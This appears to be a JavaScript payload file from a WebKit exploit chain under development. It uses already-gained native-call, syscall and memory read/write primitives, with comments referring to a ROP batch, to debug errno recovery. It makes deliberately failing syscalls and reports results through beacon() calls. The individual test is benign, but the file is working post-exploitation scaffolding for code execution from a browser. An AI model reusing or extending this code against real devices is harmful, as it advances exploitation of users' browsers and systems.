// errno-fix step 2 (test the simple hypothesis): the F6H errno=0 was a LATE read — the
// failing syscall was in the ROP batch, errno read much later in poc_main after lots of
// clobbering JS/WebKit syscalls. poc_main can itself call native_syscall/native_call in a
// clean context (every native_call prepends getpid, which SUCCEEDS and never touches errno).
// So do: failing_syscall -> errno_fn -> read_memory(&errno,4) back-to-back here, and check
// against KNOWN errnos. If we recover them, errno is fixed with zero extra plumbing (no pipe).
//   close(badfd)                         -> expect EBADF (9)
//   setsockopt(sock, IPV6, bogus_opt, 4) -> expect ENOPROTOOPT(42) or EINVAL(22)
// Read-only / benign. Back up payload.js to a UNIQUE name first.

const SYS_CLOSE = 0x6;
const SYS_SOCKET = 0x61;
const SYS_SETSOCKOPT = 0x69;
const IPPROTO_IPV6_ = 41;

function errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '9': 'EBADF', '13': 'EACCES', '14': 'EFAULT', '22': 'EINVAL', '38': 'ENOTSUP', '42': 'ENOPROTOOPT' };
  return m['' + n] || `errno=${n}`;
}

// read the true errno immediately after a failing call
function errno_now() {
  const ep = native_call(native_context.targets.errno_fn, []);
  const epn = typeof ep === 'bigint' ? Number(ep) : ep;
  if (!epn || epn <= 0x1000) return { ptr: epn, val: 'bad-ptr' };
  try {
    return { ptr: epn, val: read_uint32(read_memory(epn, 4, 'ERRT'), 0) };
  } catch (e) {
    return { ptr: epn, val: `read-fail:${e && e.message}` };
  }
}

function poc_run() { return []; } // all work in poc_main's clean context

function poc_main() {
  try {
    // Test 1: close(bad fd) -> EBADF(9)
    const r1 = Number(native_syscall(SYS_CLOSE, [0x7ffffff0]));
    const e1 = errno_now();
    beacon('ERRT', `close_ret=${r1} errno_ptr=0x${(e1.ptr || 0).toString(16)} errno=${e1.val}(${typeof e1.val === 'number' ? errname(e1.val) : '?'})`);
    flush_beacons();

    // Test 2: setsockopt with a bogus optname -> ENOPROTOOPT(42)/EINVAL(22)
    const s = Number(native_syscall(SYS_SOCKET, [28, 2, 0])); // AF_INET6, DGRAM
    const buf = malloc(4); write32(buf, 0);
    const r2 = Number(native_syscall(SYS_SETSOCKOPT, [s, IPPROTO_IPV6_, 9999, buf, 4]));
    const e2 = errno_now();
    beacon('ERRT', `socket=${s} setsockopt_ret=${r2} errno=${e2.val}(${typeof e2.val === 'number' ? errname(e2.val) : '?'})`);
    flush_beacons();

    const ok1 = typeof e1.val === 'number' && e1.val !== 0;
    const ok2 = typeof e2.val === 'number' && e2.val !== 0;
    beacon('ERRT', `VERDICT ${ok1 && ok2 ? 'ERRNO FIXED — tight poc_main read recovers true errno' : (ok1 || ok2) ? 'PARTIAL — one recovered, one 0 (investigate)' : 'STILL BROKEN — errno reads 0 even tight; needs pipe-capture'}`);
    flush_beacons();
  } catch (e) {
    beacon('ERRT', `EXC ${String((e && e.message) || e).slice(0, 90)}`);
    flush_beacons();
  }
}
